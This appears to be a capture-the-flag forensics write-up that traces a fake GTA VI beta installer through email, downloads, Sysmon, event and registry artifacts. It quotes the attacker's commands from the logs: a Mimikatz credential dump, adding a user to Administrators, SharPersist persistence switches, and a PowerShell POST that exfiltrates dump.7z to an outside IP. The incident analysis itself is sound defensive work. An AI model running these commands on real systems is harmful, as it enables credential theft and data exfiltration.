<div align="center">
<h1>Beta Gamer - Endpoint Forensics</h1>
</div>

## Scenario
A gamer attempting to access the GTA VI beta encountered issues downloading the game and reached out via email for help. The attacker persuaded the victim to download and execute a malicious installer, resulting in system compromise, persistence, privilege escalation, credential dumping, and data exfiltration.

> **Artifact:** `Developer_Machine.E01` (examined with **FTK Imager**, **Sysmon**, **Security.evtx**, **Windows Defender** logs, **Registry Explorer**, and `C:\$Extend\$UsnJrnl\$J`)

<br>

## Question 1

<table>
<tr>
<td style="background-color:#fff8dc; border-left: 5px solid #f5c518; padding: 12px 16px;">
The developer received an email flagged as junk by Mozilla Thunderbird. The email, suspected to be from an attacker, urged the developer to download GTAVI. <b>Can you identify the attacker's email address?</b>
</td>
</tr>
</table>

<br>

A quick search revealed that **Mozilla Thunderbird** stores global message indexing data inside `global-messages-sqlite.db` in the profile directory.

<div align="center">
  <img src="./Images/1.1.png" alt="Search overview of Mozilla Thunderbird forensic artifacts" width="100%"/>
</div>

Navigating to `/[root]/Users/neo-gamer/AppData/Roaming/Thunderbird/Profiles/xaqahji7.default-esr/` in **FTK Imager**, we found `global-messages-db.sqlite`.

<div align="center">
  <img src="./Images/1.2.png" alt="FTK Imager showing Thunderbird global-messages-db.sqlite" width="100%"/>
</div>

Opening `global-messages-db.sqlite` in **DB Browser for SQLite** (`messagesText_content` table) revealed emails between `harrythehacker1337@outlook.com` (`Neo Gamer`) and `gamerhelp@mail2tor.com` with the subject **`Download GTA VI Beta Not Working`**.

<div align="center">
  <img src="./Images/1.3.png" alt="DB Browser showing attacker email address and subject line" width="100%"/>
</div>

> Answer: Mozilla Thunderbird; gamerhelp@mail2tor.com; Download GTA VI Beta Not Working

<br>

## Question 2

<table>
<tr>
<td style="background-color:#fff8dc; border-left: 5px solid #f5c518; padding: 12px 16px;">
After reading the email, the user proceeded to download a malicious binary. <b>Could you specify the URL from which the binary was downloaded?</b>
</td>
</tr>
</table>

<br>

Checking `/[root]/Users/neo-gamer/Downloads/` in **FTK Imager** revealed `GTAVI_Installer_x64 (1).exe` (`7 KB`, PE header `MZ`).

<div align="center">
  <img src="./Images/2.1.png" alt="FTK Imager showing malicious executable in Downloads folder" width="100%"/>
</div>

Inspecting **Google Chrome**'s `History` database (`downloads` table) showed `C:\Users\neo-gamer\Downloads\GTAVI_Installer_x64 (1).exe` was downloaded from `https://0xguts.github.io/`.

<div align="center">
  <img src="./Images/2.2.png" alt="Chrome History downloads table showing source URL" width="100%"/>
</div>

> Answer: GTAVI_Installer_x64 (1).exe, https://0xguts.github.io/

<br>

## Question 3

<table>
<tr>
<td style="background-color:#fff8dc; border-left: 5px solid #f5c518; padding: 12px 16px;">
The attacker created a directory to store additional malicious tools. <b>Could you specify the name and path of the directory created by the attacker?</b>
</td>
</tr>
</table>

<br>

Checking **Sysmon** **Event ID `11`** (`FileCreate`) showed `chrome.exe` creating `C:\Users\neo-gamer\Downloads\GTAVI_Installer_x64 (1).exe:Zone.Identifier`, followed by `GTAVI_Installer_x64 (1).exe` dropping `winPEASx64.exe`, `SharPersist.exe`, and `UpdateCheck.exe` under `C:\Users\neo-gamer\AppData\GTAVI_Game_Temp\`.

<div align="center">
  <img src="./Images/3.1.png" alt="Sysmon FileCreate logs showing dropped binaries in staging directory" width="100%"/>
</div>

**Sysmon** **Event ID `1`** (`ProcessCreate`) confirmed `GTAVI_Installer_x64 (1).exe` executed `SharPersist.exe` and `UpdateCheck.exe`.

<div align="center">
  <img src="./Images/3.2.png" alt="Sysmon ProcessCreate logs showing SharPersist execution" width="100%"/>
</div>

Running `strings.exe` on `GTAVI_Installer_x64 (1).exe` showed `PAYLOAD:` and `ws2_32` imports, and `certutil -hashfile "GTAVI_Installer_x64 (1).exe" SHA256` returned `ffa8ece7d60d5dde43d7bfc5d90bae9fd5ae28e67ebd1c7b7152b317da243e84`.

<div align="center">
  <img src="./Images/3.3.png" alt="strings.exe and certutil SHA-256 output for the malicious installer" width="100%"/>
</div>

> Answer: ffa8ece7d60d5dde43d7bfc5d90bae9fd5ae28e67ebd1c7b7152b317da243e84; winPEASx64.exe, SharPersist.exe, UpdateCheck.exe

<br>

## Question 4

<table>
<tr>
<td style="background-color:#fff8dc; border-left: 5px solid #f5c518; padding: 12px 16px;">
The binary was executed, and upon execution, it established a connection. <b>Could you provide the IP address and port used for this connection?</b>
</td>
</tr>
</table>

<br>

`GTAVI_Installer_x64 (1).exe` was executed at `2024-12-12 15:30:39` UTC and **Sysmon** **Event ID `3`** (`NetworkConnect`) logged an outbound TCP connection at `2024-12-12 15:30:39.635` UTC to `3.147.237.39:3388` (`ec2-3-147-237-39.us-east-2.compute.amazonaws.com`).

<div align="center">
  <img src="./Images/4.png" alt="Sysmon Event ID 3 JSON payload showing C2 IP, port, and UTC timestamp" width="100%"/>
</div>

> Answer: 2024-12-12 15:30:39, 3.147.237.39:3388

<br>

## Question 5

<table>
<tr>
<td style="background-color:#fff8dc; border-left: 5px solid #f5c518; padding: 12px 16px;">
One of the dropped malicious tools was used to achieve persistence by creating a scheduled task. <b>Could you identify which tool was responsible for this action?</b>
</td>
</tr>
</table>

<br>

Filtering `Security.evtx` for **Event ID `4698`** (scheduled task creation) returned no results.

<div align="center">
  <img src="./Images/5.1.png" alt="Timeline Explorer showing Security.evtx filtered for Event ID 4698" width="100%"/>
</div>

Checking **Sysmon** logs showed `GTAVI_Installer_x64 (1).exe` dropping and running `C:\Users\neo-gamer\AppData\GTAVI_Game_Temp\SharPersist.exe` (`-t schtask`, `-t reg`, and `-t startupfolder`) to execute `UpdateCheck.exe` and create `C:\Users\neo-gamer\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\GTAVI.lnk`.

<div align="center">
  <img src="./Images/5.2.png" alt="Sysmon logs highlighting SharPersist.exe creation and startup shortcut" width="100%"/>
</div>

As documented in **SharPersist**'s reference table, switches `-t schtask`, `-t reg`, and `-t startupfolder` implement **New Scheduled Task**, **Registry**, and **Startup Folder** persistence.

<div align="center">
  <img src="./Images/5.3.png" alt="SharPersist persistence techniques documentation" width="100%"/>
</div>

> Answer: SharPersist.exe (Scheduled Task, Registry, Startup Folder)

<br>

## Question 6

<table>
<tr>
<td style="background-color:#fff8dc; border-left: 5px solid #f5c518; padding: 12px 16px;">
The attacker created a new user account. <b>Could you provide the username associated with the newly created account?</b>
</td>
</tr>
</table>

<br>

Checking `Security.evtx` (**Event ID `4720`**, `account was created`) revealed that `EC2AMAZ-KJUI6D1\dev` created `EC2AMAZ-KJUI6D1\MS-Defender-Admin` (`S-1-5-21-2930538007-104196356-3546686463-1002`).

<div align="center">
  <img src="./Images/6.png" alt="Security Event ID 4720 showing creation of disguised backdoor account" width="100%"/>
</div>

> Answer: EC2AMAZ-KJUI6D1\MS-Defender-Admin (created by EC2AMAZ-KJUI6D1\dev)

<br>

## Question 7

<table>
<tr>
<td style="background-color:#fff8dc; border-left: 5px solid #f5c518; padding: 12px 16px;">
The attacker altered a script to add the current user to the Administrator group. <b>Could you specify the path of the script that was modified for this action?</b>
</td>
</tr>
</table>

<br>

**Sysmon** **Event ID `1`** (`ProcessCreate`) showed `svchost.exe` (`Schedule`) running `powershell.exe -NoProfile -ExecutionPolicy Bypass -File "C:\Users\neo-gamer\Documents\Dir_hash.ps1"`, which executed `"C:\Windows\system32\net.exe" localgroup Administrators neo-gamer /add`.

<div align="center">
  <img src="./Images/7.png" alt="Sysmon ProcessCreate showing PowerShell script adding user to Administrators" width="100%"/>
</div>

> Answer: C:\Users\neo-gamer\Documents\Dir_hash.ps1; net.exe localgroup Administrators neo-gamer /add

<br>

## Question 8

<table>
<tr>
<td style="background-color:#fff8dc; border-left: 5px solid #f5c518; padding: 12px 16px;">
Credential dumping activity was detected by Microsoft Defender. The attacker executed a command to dump credentials. <b>Could you provide the specific date and time when this activity occurred?</b>
</td>
</tr>
</table>

<br>

**Windows Defender** logged **`HackTool:Win32/Mimikatz.I`** at `2024-12-13T15:06:55.905Z` for `C:\Users\neo-gamer\AppData\GTAVI_Game_Temp\notkatz.exe privilege::debug sekurlsa::logonpasswords exit`.

<div align="center">
  <img src="./Images/8.png" alt="Windows Defender log showing Mimikatz detection on notkatz.exe" width="100%"/>
</div>

> Answer: C:\Users\neo-gamer\AppData\GTAVI_Game_Temp\notkatz.exe privilege::debug sekurlsa::logonpasswords exit; HackTool:Win32/Mimikatz.I

<br>

## Question 9

<table>
<tr>
<td style="background-color:#fff8dc; border-left: 5px solid #f5c518; padding: 12px 16px;">
The attacker modified the registry to disable Defender's Real-Time Monitoring. <b>Could you provide the specific date and time when this action occurred?</b>
</td>
</tr>
</table>

<br>

Filtering the **Windows Defender** Operational log (`wd.csv`) for **Event ID `5001`** showed real-time protection disabled on `EC2AMAZ-KJUI6D1` at `2024-12-13 16:05:47` UTC.

<div align="center">
  <img src="./Images/9.png" alt="Windows Defender Event ID 5001 showing protection disabled" width="100%"/>
</div>

> Answer: 2024-12-13 16:05:47, Event ID 5001

<br>

## Question 10

<table>
<tr>
<td style="background-color:#fff8dc; border-left: 5px solid #f5c518; padding: 12px 16px;">
The attacker logged in using the newly created user account. <b>Could you provide the IP address from which this login occurred?</b>
</td>
</tr>
</table>

<br>

Checking `Security.evtx` (**Event ID `4624`**, `Successful logon`) showed `EC2AMAZ-KJUI6D1\MS-Defender-Admin` authenticating from `DESKTOP-1HTKTGB` (`18.116.26.22...`).

<div align="center">
  <img src="./Images/10.png" alt="Security Event ID 4624 showing remote logon to MS-Defender-Admin" width="100%"/>
</div>

> Answer: DESKTOP-1HTKTGB (18.116.26.22)

<br>

## Question 11

<table>
<tr>
<td style="background-color:#fff8dc; border-left: 5px solid #f5c518; padding: 12px 16px;">
<b>What files were downloaded onto the system by the newly created user account?</b>
</td>
</tr>
</table>

<br>

Filtering **Sysmon** with `RuleName: Downloads` and username `EC2AMAZ-KJUI6D1\MS-Defender-Admin` showed `chrome.exe` downloading `C:\Users\MS-Defender-Admin\Downloads\7z2409-x64.exe` and `C:\Users\MS-Defender-Admin\Downloads\python-3.13.1-amd64.exe`.

<div align="center">
  <img src="./Images/11.png" alt="Sysmon Downloads logs showing 7-Zip and Python installers" width="100%"/>
</div>

> Answer: 7z2409-x64.exe, python-3.13.1-amd64.exe

<br>

## Question 12

<table>
<tr>
<td style="background-color:#fff8dc; border-left: 5px solid #f5c518; padding: 12px 16px;">
The attacker utilized one of the tools downloaded by the newly created user to archive specific directories, potentially for exfiltration purposes. <b>Could you provide the names of the directories that were archived?</b>
</td>
</tr>
</table>

<br>

I extracted `C:\Users\MS-Defender-Admin\NTUSER.DAT` using **FTK Imager**...

<div align="center">
  <img src="./Images/12.1.png" alt="FTK Imager showing MS-Defender-Admin NTUSER.DAT registry hive" width="100%"/>
</div>

...and inspected `Software\7-Zip\Compression\ArcHistory` in **Registry Explorer**, revealing `C:\Users\MS-Defender-Admin\Documents\Defender Temp Files.7z` and `C:\Users\neo-gamer\AppData\Local\Thunderbird.7z`.

<div align="center">
  <img src="./Images/12.2.png" alt="Registry Explorer showing 7-Zip ArcHistory entries" width="100%"/>
</div>

> Answer: C:\Users\MS-Defender-Admin\Documents\Defender Temp Files.7z, C:\Users\neo-gamer\AppData\Local\Thunderbird.7z

<br>

## Question 13

<table>
<tr>
<td style="background-color:#fff8dc; border-left: 5px solid #f5c518; padding: 12px 16px;">
During the analysis, a final compressed file containing the archived data was identified. <b>Could you provide the name of this archive file?</b>
</td>
</tr>
</table>

<br>

I extracted `C:\$Extend\$UsnJrnl\$J` using **FTK Imager**.

<div align="center">
  <img src="./Images/13.1.png" alt="FTK Imager showing $Extend/$UsnJrnl/$J artifact" width="100%"/>
</div>

Parsing `$J` and inspecting it in **Timeline Explorer** showed `Defender Temp Files.7z` renamed to `dump.7z` at `2024-12-13 16:27:10` UTC.

<div align="center">
  <img src="./Images/13.2.png" alt="Timeline Explorer showing USN Journal rename to dump.7z" width="100%"/>
</div>

> Answer: C:\$Extend\$UsnJrnl\$J, dump.7z

<br>

## Question 14

<table>
<tr>
<td style="background-color:#fff8dc; border-left: 5px solid #f5c518; padding: 12px 16px;">
Several commands were identified that suggest an exfiltration attempt, where the attacker was transferring the archive to a remote server. <b>Could you provide the IP address and port number used for this data exfiltration?</b>
</td>
</tr>
</table>

<br>

Checking `C:\Users\MS-Defender-Admin\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt` in **FTK Imager** showed failed `curl` attempts followed by `Invoke-WebRequest -Uri 3.147.237.39:8888 -Method POST -InFile "dump.7z" -usebasicparsing` sending `dump.7z` to `3.147.237.39:8888`.

<div align="center">
  <img src="./Images/14.png" alt="ConsoleHost_history.txt showing PowerShell POST exfiltration to C2" width="100%"/>
</div>

> Answer: Invoke-WebRequest -Uri 3.147.237.39:8888 -Method POST -InFile "dump.7z" -usebasicparsing; 3.147.237.39:8888
